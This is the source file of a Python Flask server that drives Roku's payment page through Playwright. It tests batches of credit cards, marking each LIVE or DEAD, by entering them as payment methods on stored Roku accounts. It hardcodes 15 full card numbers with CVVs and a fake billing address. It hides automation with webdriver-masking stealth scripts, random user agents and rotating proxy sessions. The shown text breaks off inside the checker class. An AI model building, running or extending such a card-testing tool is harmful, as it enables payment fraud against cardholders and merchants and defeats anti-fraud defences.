# server.py — v7.8
#  · v7.8: FIX CRÍTICO url_at_submit se leía después del click → falso negativo
#  · v7.8: FIX CRÍTICO _force_fill dispara input+change+blur para React/MUI
#  · v7.8: FIX submit robusto — verifica disabled/aria-disabled + fallback form.submit() JS
#  · v7.8: FIX selectores OTP expandidos (data-cy verification, aria-label, placeholder)
#  · v7.8: detección de bloqueos dentro del loop de _wait_login_outcome
#  · Worker dedicado Playwright (fix thread-safety → modal persiste entre requests)
#  · DEAD → NO cierra modal; siguiente tarjeta solo replace 16 dígitos + fecha + Guardar
#  · LIVE → cierra modal (se reabre para la siguiente)
#  · Screenshot SIEMPRE, capturado ANTES de cerrar Playwright
#  · Proxy Smartproxy con rotación de IP por sesión
#  · v7.6: reload timeout → abortar (no colgar el worker)
#  · v7.6: _w_close_session con timeouts + pkill fallback
#  · v7.6: worker timeout 180s, Retry-After 60, /api/cancel-current
#  · v7.7: submit con 3 estrategias + screenshot post-submit + detección de bloqueos
#  · v7.7: _wait_login_outcome con logs progreso + fail-fast 45s
#  · v7.7: _detect_otp_prompt optimizado (inputs primero)
import os
import re
import time
import base64
import logging
import random
import threading
import queue
import uuid
import secrets
import subprocess
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

import account_store
from mailtm_email import MailTMEmail

# ========== CONFIGURACIÓN ==========
HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
ROKU_HOME_URL = 'https://my.roku.com/'
ROKU_ACCOUNT_URL = 'https://my.roku.com/account'
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'

SYNC_TOKEN = os.environ.get('SYNC_TOKEN', '')

OTP_WAIT = int(os.environ.get('OTP_WAIT', '120'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '2'))
MAX_ACCOUNT_RETRIES = int(os.environ.get('MAX_ACCOUNT_RETRIES', '3'))
POST_OTP_REDIRECT_WAIT = int(os.environ.get('POST_OTP_REDIRECT_WAIT', '45'))

MAX_CONSECUTIVE_TEMP_ERRORS = int(os.environ.get('MAX_CONSECUTIVE_TEMP_ERRORS', '3'))

DEBUG_SCREENSHOTS_DIR = os.environ.get('DEBUG_SCREENSHOTS_DIR', './debug_screenshots')
ENABLE_DEBUG_SCREENSHOTS = os.environ.get('ENABLE_DEBUG_SCREENSHOTS', 'true').lower() == 'true'

# ═══════════════════════════════════════════════════════════════════
# 🔌 PROXY CONFIG (Smartproxy u otro HTTP rotativo con auth)
# ═══════════════════════════════════════════════════════════════════
PROXY_ENABLED = os.environ.get('PROXY_ENABLED', 'false').lower() == 'true'
PROXY_HOST = os.environ.get('PROXY_HOST', '')
PROXY_PORT = os.environ.get('PROXY_PORT', '')
PROXY_USER = os.environ.get('PROXY_USER', '')
PROXY_PASS = os.environ.get('PROXY_PASS', '')
PROXY_ROTATE_SESSION = os.environ.get('PROXY_ROTATE_SESSION', 'true').lower() == 'true'
PROXY_SESSION_LIFE_MIN = int(os.environ.get('PROXY_SESSION_LIFE_MIN', '30'))


def _build_proxy_config():
    if not PROXY_ENABLED or not PROXY_HOST or not PROXY_PORT:
        return None
    username = PROXY_USER
    if PROXY_ROTATE_SESSION and username:
        if '_session-' not in username:
            session_id = secrets.token_hex(6)
            username = f"{username}_session-{session_id}"
            if PROXY_SESSION_LIFE_MIN > 0 and '_life-' not in username:
                username = f"{username}_life-{PROXY_SESSION_LIFE_MIN}"
    return {
        'server': f'http://{PROXY_HOST}:{PROXY_PORT}',
        'username': username,
        'password': PROXY_PASS,
    }


BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
FIXED_CVV = "0000"

CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258",
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

_check_lock = threading.Lock()


def _url_is_auth(url):
    u = (url or "").lower()
    return any(x in u for x in ('/signin', '/login', '/auth', 'sessiontimeout'))


def _force_all_ready_on_boot():
    try:
        stats_before = account_store.stats()
        logger.warning(f"📊 Stats ANTES de force-ready: {stats_before}")
        all_accs = account_store.list_accounts()
        logger.warning(f"📂 Cuentas encontradas en store: {len(all_accs)}")
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            status = acc.get('status', 'unknown')
            if email and status != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        stats_after = account_store.stats()
        logger.warning(f"📊 Stats DESPUÉS: {stats_after} | forzadas: {forced}")
        return forced
    except Exception as e:
        logger.error(f"❌ _force_all_ready_on_boot falló: {e}")
        return 0


# ═══════════════════════════════════════════════════════════════════
# WORKER DEDICADO
# ═══════════════════════════════════════════════════════════════════

_worker_queue = queue.Queue()
_worker_results = {}
_worker_results_lock = threading.Lock()
_worker_thread = None
_worker_started_lock = threading.Lock()

_worker_state = {
    'checker': None, 'playwright': None, 'browser': None,
    'context': None, 'page': None,
    'account_email': None, 'account_password': None,
    'email_id': None, 'mailtm_password': None,
    'created_at': None, 'last_used_at': None,
}


def _ensure_worker():
    global _worker_thread
    with _worker_started_lock:
        if _worker_thread is not None and _worker_thread.is_alive():
            return
        _worker_thread = threading.Thread(
            target=_worker_loop, daemon=True, name="playwright-worker"
        )
        _worker_thread.start()
        logger.info("🧵 Worker Playwright iniciado")


def _worker_loop():
    while True:
        try:
            job = _worker_queue.get()
        except Exception:
            continue
        if job is None:
            break
        job_id, func, args, kwargs = job
        try:
            result = func(*args, **kwargs)
            with _worker_results_lock:
                _worker_results[job_id] = ('ok', result)
        except Exception as e:
            logger.error(f"❌ Worker job error: {e}")
            with _worker_results_lock:
                _worker_results[job_id] = ('error', e)


def _submit_to_worker(func, *args, timeout=900, **kwargs):
    _ensure_worker()
    job_id = str(uuid.uuid4())
    _worker_queue.put((job_id, func, args, kwargs))
    start = time.time()
    while time.time() - start < timeout:
        with _worker_results_lock:
            res = _worker_results.get(job_id)
        if res is not None:
            with _worker_results_lock:
                _worker_results.pop(job_id, None)
            status, result = res
            if status == 'error':
                raise result
            return result
        time.sleep(0.05)
    with _worker_results_lock:
        _worker_results.pop(job_id, None)
    raise TimeoutError(f"Worker timeout after {timeout}s")


def _kill_orphan_chromium(reason=""):
    try:
        r = subprocess.run(
            ['pkill', '-9', '-f', 'chrom.*--disable-blink-features=AutomationControlled'],
            timeout=5, capture_output=True
        )
        if r.returncode == 0:
            logger.warning(f"🔪 Chromium huérfano killed ({reason or 'manual'})")
        return True
    except Exception as e:
        logger.debug(f"pkill failed: {e}")
        return False


# ── operaciones que corren DENTRO del worker ─────────────────
def _w_create_session():
    tried = []
    for attempt in range(1, MAX_ACCOUNT_RETRIES + 1):
        account = account_store.get_next_ready(exclude_emails=tried)
        if not account:
            logger.error(f"❌ get_next_ready None. Stats: {account_store.stats()}")
            return None, None
        email = account['email']
        email_id = account.get('email_id')
        mailtm_password = account.get('mailtm_password')
        tried.append(email)
        logger.info(f"═══ [crear sesión] {attempt}/{MAX_ACCOUNT_RETRIES} cuenta={email} ═══")
        checker = RokuPaymentChecker(headless=HEADLESS)
        playwright = browser = context = page = None
        try:
            playwright = sync_playwright().start()
            browser = checker._launch_browser(playwright)
            ua = checker._random_user_agent()
            vp = checker._random_viewport()
            proxy_config = _build_proxy_config()
            context_kwargs = dict(
                user_agent=ua, viewport=vp, locale='es-MX',
                timezone_id='America/Mexico_City',
                extra_http_headers={
                    'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                    'DNT': '1',
                },
                ignore_https_errors=True,
            )
            if proxy_config:
                context_kwargs['proxy'] = proxy_config
                logger.info(
                    f"🔌 Proxy activo → {proxy_config['server']} | "
                    f"user={proxy_config['username'][:80]}"
                )
            else:
                logger.info("🔌 Proxy DESHABILITADO (conexión directa)")
            context = browser.new_context(**context_kwargs)
            try:
                context.clear_cookies()
                context.clear_permissions()
            except Exception:
                pass
            context.add_init_script(checker._stealth_js())
            page = context.new_page()
            login_ok = checker.login_existing_account(
                page, email, account['password'], email_id, mailtm_password,
            )
            if not login_ok:
                logger.warning("   ⚠️ Login falló → ready y probar siguiente")
                account_store.mark_ready(email, "login_failed_retry_available")
                checker._cleanup(page, context, browser, playwright)
                continue
            _worker_state.update({
                'checker': checker, 'playwright': playwright, 'browser': browser,
                'context': context, 'page': page, 'account_email': email,
                'account_password': account['password'], 'email_id': email_id,
                'mailtm_password': mailtm_password,
                'created_at': datetime.now(), 'last_used_at': datetime.now(),
            })
            logger.info(f"✅ Sesión creada: {email}")
            return email, page
        except Exception as e:
            logger.error(f"❌ Excepción creando sesión: {e}")
            try:
                checker._cleanup(page, context, browser, playwright)
            except Exception:
                pass
            try:
                account_store.mark_ready(email, f"create_session_error: {str(e)[:60]}")
            except Exception:
                pass
            continue
    return None, None


def _w_close_session(reason="session_closed"):
    if _worker_state['page']:
        email = _worker_state['account_email']
        logger.info(f"🔒 Cerrando sesión de {email} (reason={reason})")
        try:
            if email:
                account_store.mark_ready(email, reason)
                logger.info(f"🔓 {email} → ready")
        except Exception as e:
            logger.warning(f"⚠️ No se pudo marcar ready: {e}")

    def _close_with_timeout(obj, closer, name, tmo_s):
        if not obj:
            return True
        done = threading.Event()

        def _run():
            try:
                closer(obj)
            except Exception:
                pass
            finally:
                done.set()

        t = threading.Thread(target=_run, daemon=True)
        t.start()
        if not done.wait(timeout=tmo_s):
            logger.warning(f"⚠️ {name}.close() timeout tras {tmo_s}s → colgado")
            return False
        return True

    _close_with_timeout(_worker_state.get('page'), lambda o: o.close(), 'page', 8)
    _close_with_timeout(_worker_state.get('context'), lambda o: o.close(), 'context', 8)
    ok_browser = _close_with_timeout(_worker_state.get('browser'), lambda o: o.close(), 'browser', 12)
    _close_with_timeout(_worker_state.get('playwright'), lambda o: o.stop(), 'playwright', 8)

    if not ok_browser:
        _kill_orphan_chromium(reason=reason)

    _worker_state.update({
        'checker': None, 'playwright': None, 'browser': None,
        'context': None, 'page': None, 'account_email': None,
        'account_password': None, 'email_id': None, 'mailtm_password': None,
        'created_at': None, 'last_used_at': None,
    })


def _w_is_alive():
    if not _worker_state['page']:
        return False
    try:
        url = _worker_state['page'].url or ""
        if _url_is_auth(url):
            logger.warning(f"⚠️ Sesión expirada (URL={url[:90]})")
            _w_close_session("session_expired_signin")
            return False
        _ = _worker_state['page'].url
        return True
    except Exception as e:
        logger.warning(f"⚠️ Sesión muerta: {e}")
        _w_close_session("browser_died")
        return False


def _w_session_status():
    alive = _w_is_alive()
    return {
        'active': alive,
        'account': _worker_state['account_email'] if alive else None,
        'created_at': _worker_state['created_at'].isoformat() if _worker_state['created_at'] else None,
        'last_used_at': _worker_state['last_used_at'].isoformat() if _worker_state['last_used_at'] else None,
    }


def _w_process_payment(cards):
    if not _w_is_alive():
        if _worker_state['page'] or _worker_state['account_email']:
            _w_close_session(reason="browser_died_preflight")
        logger.info("🆕 Creando nueva sesión")
        email, page = _w_create_session()
        if not page:
            return {
                'ok': False, 'no_accounts': True,
                'stats': account_store.stats(),
                'card_results': [], 'email': None, 'close_reason': None,
                'screenshot': None, 'screenshot_reason': None, 'screenshot_card': None,
            }

    checker = _worker_state['checker']
    page = _worker_state['page']
    email = _worker_state['account_email']
    account_info = {
        'email': email,
        'password': _worker_state.get('account_password'),
        'email_id': _worker_state.get('email_id'),
        'mailtm_password': _worker_state.get('mailtm_password'),
    }
    logger.info(f"🌐 [check-card] {len(cards)} tarjeta(s)")

    try:
        card_results, close_reason = checker._process_payment(
            page, cards, account_info=account_info
        )
    except Exception as e:
        logger.error(f"❌ Error en payment: {e}")
        try:
            checker._ensure_screenshot(page, f"exception_{str(e)[:30]}")
        except Exception:
            pass
        _w_close_session(f"process_payment_exception: {str(e)[:60]}")
        return {
            'ok': False, 'no_accounts': False,
            'reason': f'exception: {str(e)[:100]}',
            'card_results': [], 'email': email, 'close_reason': None,
            'screenshot': checker._last_result_screenshot,
            'screenshot_reason': checker._last_result_reason,
            'screenshot_card': checker._last_result_card,
        }

    try:
        checker._ensure_screenshot(page, close_reason or "batch_end")
    except Exception:
        pass

    if close_reason:
        _w_close_session(close_reason)
    else:
        ended_in_auth = False
        try:
            ended_in_auth = checker._page_is_auth(page)
        except Exception:
            ended_in_auth = True
        if ended_in_auth:
            logger.warning("🚪 check-card terminó en signin → cerrando sesión")
            _w_close_session("ended_in_signin")
            close_reason = "ended_in_signin"

    return {
        'ok': True, 'no_accounts': False,
        'card_results': card_results, 'email': email, 'close_reason': close_reason,
        'screenshot': checker._last_result_screenshot,
        'screenshot_reason': checker._last_result_reason,
        'screenshot_card': checker._last_result_card,
    }


def _w_warm_session():
    if _w_is_alive():
        return {
            'success': True, 'status': 'ALREADY_ACTIVE',
            'session_account': _worker_state['account_email'],
        }
    email, page = _w_create_session()
    if not page:
        return {
            'success': False, 'status': 'NO_ACCOUNTS',
            'stats': account_store.stats(),
        }
    return {
        'success': True, 'status': 'SESSION_READY',
        'email': email, 'url': page.url,
    }


def _w_end_session():
    _w_close_session("manual_end_session")
    return {'success': True}


# =====================================================================
# CHECKER — v7.8
# =====================================================================
class RokuPaymentChecker:
    PAYMENT_PAUSE = 0.8
    FAST_PAUSE = 0.3

    def __init__(self, headless=True):
        self.headless = headless
        self._last_result_screenshot = None
        self._last_result_reason = None
        self._last_result_card = None
        self._consecutive_temp_errors = 0
        if ENABLE_DEBUG_SCREENSHOTS:
            try:
                os.makedirs(DEBUG_SCREENSHOTS_DIR, exist_ok=True)
            except Exception:
                pass

    # ── DEBUG / CAPTURE ──────────────────────────────────────
    def _debug_shot(self, page, event, extra=""):
        try:
            url = ""
            try:
                url = page.url or ""
            except Exception:
                pass
            logger.info(f"📸 [{event}] url={url[:100]} {extra}")
            if not ENABLE_DEBUG_SCREENSHOTS:
                return
            ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
            safe = re.sub(r'[^a-zA-Z0-9_-]+', '_', event)[:50]
            path = os.path.join(DEBUG_SCREENSHOTS_DIR, f"{ts}_{safe}.png")
            ss = page.screenshot(full_page=True, timeout=5000)
            with open(path, 'wb') as f:
                f.write(ss)
            logger.info(f"📸 guardado: {path}")
        except Exception as e:
            logger.debug(f"debug_shot failed: {e}")

    def _capture_result_state(self, page, card_last4, reason):
        for attempt in range(3):
            try:
                ss = page.screenshot(full_page=True, timeout=5000)
                self._last_result_screenshot = base64.b64encode(ss).decode()
                self._last_result_reason = reason
                self._last_result_card = card_last4
                if ENABLE_DEBUG_SCREENSHOTS:
                    try:
                        ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
                        path = os.path.join(
                            DEBUG_SCREENSHOTS_DIR,
                            f"{ts}_result_{reason}_{card_last4}.png"
                        )
                        with open(path, 'wb') as f:
                            f.write(ss)
                        logger.info(f"📸 resultado guardado: {path}")
                    except Exception:
                        pass
                return
            except Exception as e:
                if attempt < 2 and 'closed' in str(e).lower():
                    logger.warning(f"⚠️ screenshot intento {attempt+1}: {e}")
                    time.sleep(0.4)
                else:
                    logger.warning(f"⚠️ No se pudo capturar screenshot: {e}")
                    return

    def _ensure_screenshot(self, page, reason="no_result"):
        if self._last_result_screenshot:
            return
        try:
            self._capture_result_state(page, "0000", reason)
            logger.info(f"📸 screenshot final (fallback): {reason}")
        except Exception:
            pass

    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', { get: () => ['es-MX', 'es', 'en-US', 'en'] });
            Object.defineProperty(navigator, 'plugins', {
                get: () => [{ name: 'PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' }]
            });
            if (!window.chrome) { window.chrome = { runtime: {}, loadTimes: function() {}, csi: function() {}, app: {} }; }
            Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
            Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });
            Object.defineProperty(navigator, 'vendor', { get: () => 'Google Inc.' });
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Array;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Promise;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Symbol;
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ])

    def _random_viewport(self):
        return random.choice([
            {'width': 1366, 'height': 768},
            {'width': 1920, 'height': 1080},
            {'width': 1536, 'height': 864},
        ])

    def _launch_browser(self, playwright):
        logger.info(f"🌐 Lanzando Chromium (headless={self.headless})...")
        browser = playwright.chromium.launch(
            headless=self.headless,
            slow_mo=0,
            args=[
                '--no-sandbox', '--disable-setuid-sandbox',
                '--disable-blink-features=AutomationControlled',
                '--disable-dev-shm-usage',
                '--no-first-run', '--no-default-browser-check',
                '--disable-gpu', '--disable-software-rasterizer',
                '--disable-application-cache',
                '--disk-cache-size=1', '--media-cache-size=1',
            ]
        )
        logger.info("🌐 Chromium lanzado ✅")
        return browser

    def _cleanup(self, page, context, browser, playwright):
        for obj, name in ((page, "page"), (context, "context"),
                          (browser, "browser"), (playwright, "playwright")):
            try:
                if obj:
                    obj.close() if name != "playwright" else obj.stop()
            except Exception:
                pass

    def _human_delay(self, min_s=0.05, max_s=0.15):
        time.sleep(random.uniform(min_s, max_s))

    # ── DETECCIÓN DE ESTADO ──────────────────────────────────
    def _page_is_logged_in(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return False
            for sel in [
                'button:has-text("Actualizar métodos de pago")',
                '[data-cy="payment-title"]',
                'p:has-text("Tarjeta de crédito o débito")',
                'text=Reemplazar el método de pago',
                'a[href*="/account"] >> text=Mi cuenta',
                'nav >> text=Mi cuenta',
                'button:has-text("Agregar método de pago")',
                'input#roku-pay-card-form-number',
            ]:
                try:
                    if page.locator(sel).first.is_visible(timeout=300):
                        return True
                except Exception:
                    pass
            try:
                dialogs = page.locator('[role="dialog"]')
                for i in range(min(dialogs.count(), 3)):
                    d = dialogs.nth(i)
                    if d.is_visible(timeout=100):
                        txt = (d.inner_text(timeout=200) or "").lower()
                        if any(kw in txt for kw in
                               ('tarjeta', 'card', 'cvv', 'vence', 'vencimiento', 'expir')):
                            return True
            except Exception:
                pass
            return False
        except Exception:
            return False

    def _page_is_auth(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return True
            for sel in [
                'input[type="password"]',
                'input[type="email"]',
                'input#email',
                'input#password',
                'button:has-text("Iniciar sesión")',
                'button:has-text("Sign In")',
            ]:
                try:
                    if page.locator(sel).first.is_visible(timeout=200):
                        return True
                except Exception:
                    pass
            return False
        except Exception:
            return False

    def _wait_for_login_state(self, page, timeout_s=6):
        start = time.time()
        while time.time() - start < timeout_s:
            try:
                url = (page.url or "").lower()
                if _url_is_auth(url):
                    return 'auth'
                if self._page_is_logged_in(page):
                    return 'logged_in'
                if 'payment/account' in url:
                    time.sleep(0.3)
                    continue
            except Exception:
                pass
            time.sleep(0.2)
        return 'unknown'

    # ── FILL HELPERS ─────────────────────────────────────────
    def _verify_fill(self, locator, value):
        try:
            current = locator.input_value() or ""
            value_digits = re.sub(r'\D', '', value)
            if value_digits and len(value_digits) >= 4:
                return re.sub(r'\D', '', current) == value_digits
            return current == value
        except Exception:
            return False

    def _wait_for_input(self, page, selectors, timeout_s=10):
        start = time.time()
        while time.time() - start < timeout_s:
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0:
                        try:
                            loc.wait_for(state='visible', timeout=500)
                            return loc
                        except Exception:
                            pass
                except Exception:
                    pass
            time.sleep(0.2)
        return None

    def _force_fill(self, locator, value):
        """
        v7.8: dispara input+change+blur+Tab para que React/MUI registren el valor.
        Sin esto, Roku mantiene el botón submit internamente bloqueado.
        """
        try:
            locator.click(timeout=3000)
        except Exception:
            try:
                locator.click(force=True, timeout=2000)
            except Exception:
                pass
        try:
            locator.fill("", timeout=2000)
        except Exception:
            pass

        filled = False
        try:
            locator.fill(value, timeout=3000)
            filled = True
        except Exception:
            try:
                locator.fill(value, force=True, timeout=3000)
                filled = True
            except Exception:
                try:
                    locator.press_sequentially(value, timeout=10000)
                    filled = True
                except Exception:
                    return False

        if filled:
            # v7.8: notificar a React/MUI que el valor cambió
            try:
                locator.dispatch_event("input")
            except Exception:
                pass
            try:
                locator.dispatch_event("change")
            except Exception:
                pass
            try:
                locator.dispatch_event("blur")
            except Exception:
                pass
            # v7.8: Tab para forzar validación onBlur
            try:
                locator.press("Tab")
            except Exception:
                pass
        return filled

    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                if self._force_fill(loc, value) and self._verify_fill(loc, value):
                    logger.info(f"      ✅ {field_name} = '{loc.input_value()}'")
                    return True
            except Exception:
                pass
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
            'input[autocomplete*="cc-number" i]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                try:
                    loc.wait_for(state='visible', timeout=2000)
                except Exception:
                    pass
                if not loc.is_visible():
                    continue
                if not self._force_fill(loc, card_number):
                    continue
                current = loc.input_value()
                if re.sub(r'\D', '', current) == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{current}'")
                    return True
            except Exception:
                pass
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                try:
                    loc.wait_for(state='visible', timeout=1500)
                except Exception:
                    pass
                if not loc.is_visible():
                    continue
                current = loc.input_value() or ""
                if len(re.sub(r'\D', '', current)) >= 13:
                    return self._replace_card_number(page, card_number)
                return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except Exception:
                continue
        return False

    def _ensure_address_filled(self, page):
        fields = [
            (['input#roku-pay-billing-address-line1'], BILLING_ADDRESS, "Dirección"),
            (['input#roku-pay-billing-address-city'], BILLING_CITY, "Ciudad"),
            (['input#roku-pay-billing-address-state'], BILLING_REGION, "Región"),
            (['input#roku-pay-billing-address-postalCode'], BILLING_POSTAL, "Código Postal"),
        ]
        for selectors, value, name in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible() and loc.input_value().strip():
                        filled = True
                        break
                except Exception:
                    pass
            if not filled:
                self._fill_mui_input(page, selectors, value, name)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                btn.click()
                self._human_delay(0.3, 0.6)
                return True
        except Exception:
            pass
        try:
            page.keyboard.press("Escape")
            self._human_delay(0.2, 0.4)
            return True
        except Exception:
            pass
        return False

    def _modal_is_open(self, page):
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
            'input[autocomplete*="cc-number" i]',
            'input[id*="card" i][type="text"]',
            'input[name*="card" i][type="text"]',
            '[data-cy*="card-form" i]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        try:
            dialogs = page.locator('[role="dialog"]')
            for i in range(min(dialogs.count(), 3)):
                d = dialogs.nth(i)
                if d.is_visible(timeout=100):
                    txt = (d.inner_text(timeout=200) or "").lower()
                    if any(kw in txt for kw in
                           ('tarjeta', 'card', 'cvv', 'vence', 'vencimiento', 'expir')):
                        return True
        except Exception:
            pass
        return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                option.click()
                logger.info("   ✅ Panel abierto")
                self._human_delay(0.3, 0.6)
                return True
        except Exception:
            pass
        try:
            page.locator('text=Tarjeta de crédito').first.click(timeout=2000)
            logger.info("   ✅ Panel abierto (fallback)")
            self._human_delay(0.3, 0.6)
            return True
        except Exception:
            pass
        return False

    def _click_replace_payment_method(self, page):
        self._human_delay(0.2, 0.4)
        clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                link.click()
                clicked = True
        except Exception:
            pass
        if not clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    clicked = True
            except Exception:
                pass
        if not clicked:
            return self._open_card_panel_normal(page)
        self._human_delay(0.4, 0.8)
        if self._modal_is_open(page):
            logger.info("   ✅ Panel abierto (tras Reemplazar)")
            return True
        return self._open_card_panel_normal(page)

    def _open_panel_any(self, page):
        if self._page_is_auth(page):
            self._debug_shot(page, "panel_start_in_auth")
            return False
        if self._open_card_panel_normal(page):
            return True
        self._debug_shot(page, "panel_normal_failed")
        logger.info("   ℹ️ Panel normal falló → probando 'Reemplazar'")
        if self._click_replace_payment_method(page):
            return True
        self._debug_shot(page, "panel_replace_failed")
        return False

    def _ensure_login_after_reload(self, page, account_info):
        if not self._page_is_auth(page):
            return True
        logger.warning(f"   ⚠️ Re-login mismo contexto")
        try:
            ok = self.login_existing_account(
                page, account_info['email'], account_info['password'],
                account_info.get('email_id'), account_info.get('mailtm_password'),
            )
            if ok:
                logger.info("   ✅ Re-login OK")
                if 'payment/account' not in page.url.lower():
                    try:
                        page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                        self._human_delay(0.5, 1.0)
                    except Exception:
                        pass
                return True
            return False
        except Exception as e:
            logger.error(f"   ❌ Excepción re-login: {e}")
            return False

    def _navigate_to_payment_page(self, page, account_info=None):
        if self._page_is_auth(page):
            self._debug_shot(page, "nav_in_auth")
            logger.warning(f"   ⚠️ En signin → relogin in-place")
            if account_info and account_info.get('password'):
                try:
                    ok = self.login_existing_account(
                        page, account_info['email'], account_info['password'],
                        account_info.get('email_id'), account_info.get('mailtm_password'),
                    )
                    if ok:
                        if 'payment/account' not in page.url.lower():
                            try:
                                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                                self._human_delay(0.5, 1.0)
                            except Exception:
                                pass
                        st = self._wait_for_login_state(page, timeout_s=4)
                        return st == 'logged_in'
                except Exception as e:
                    logger.error(f"   ❌ Re-login excepción: {e}")
            return False

        if 'payment/account' in page.url.lower():
            st = self._wait_for_login_state(page, timeout_s=3)
            if st == 'logged_in':
                return True
            if st == 'auth':
                return False
            logger.info("   ℹ️ payment URL sin señales → re-goto")
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(0.8, 1.5)
                st = self._wait_for_login_state(page, timeout_s=5)
                if st == 'auth':
                    return False
                return True
            except Exception:
                return False

        if 'my.roku.com/account' not in page.url.lower():
            if 'my.roku.com' not in page.url.lower():
                try:
                    page.goto(ROKU_HOME_URL, wait_until='domcontentloaded', timeout=20000)
                    self._human_delay(0.3, 0.6)
                except PlaywrightTimeout:
                    pass
            clicked = False
            try:
                account_link = page.get_by_role("menuitem", name="Mi cuenta").first
                if account_link.count() == 0:
                    account_link = page.locator('a.nav-link[href*="/account"]').first
                if account_link.count() > 0 and account_link.is_visible():
                    account_link.click()
                    self._human_delay(0.4, 0.8)
                    clicked = True
            except Exception:
                pass
            if not clicked or 'my.roku.com/account' not in page.url.lower():
                try:
                    page.goto(ROKU_ACCOUNT_URL, wait_until='domcontentloaded', timeout=20000)
                    self._human_delay(0.4, 0.8)
                except PlaywrightTimeout:
                    pass

        if self._page_is_auth(page):
            return False

        clicked_payment = False
        try:
            payment_btn = page.locator(
                'p[data-cy="payment-title"], '
                'a[href*="/payment"], '
                'button:has-text("Actualizar métodos de pago")'
            ).first
            if payment_btn.count() == 0:
                payment_btn = page.get_by_text(re.compile(
                    r"actualizar m[ée]todos de pago|update payment", re.IGNORECASE
                )).first
            if payment_btn.count() > 0 and payment_btn.is_visible():
                payment_btn.click()
                self._human_delay(0.5, 1.0)
                clicked_payment = True
        except Exception:
            pass

        if 'payment/account' in page.url.lower():
            st = self._wait_for_login_state(page, timeout_s=3)
            return st in ('logged_in', 'unknown')

        if not clicked_payment:
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(0.3, 0.6)
            except PlaywrightTimeout:
                pass

        st = self._wait_for_login_state(page, timeout_s=3)
        return st in ('logged_in', 'unknown')

    def _ensure_modal_ready(self, page, account_info=None):
        if self._modal_is_open(page):
            logger.info("   ✅ Modal YA abierto → reutilizando")
            return True
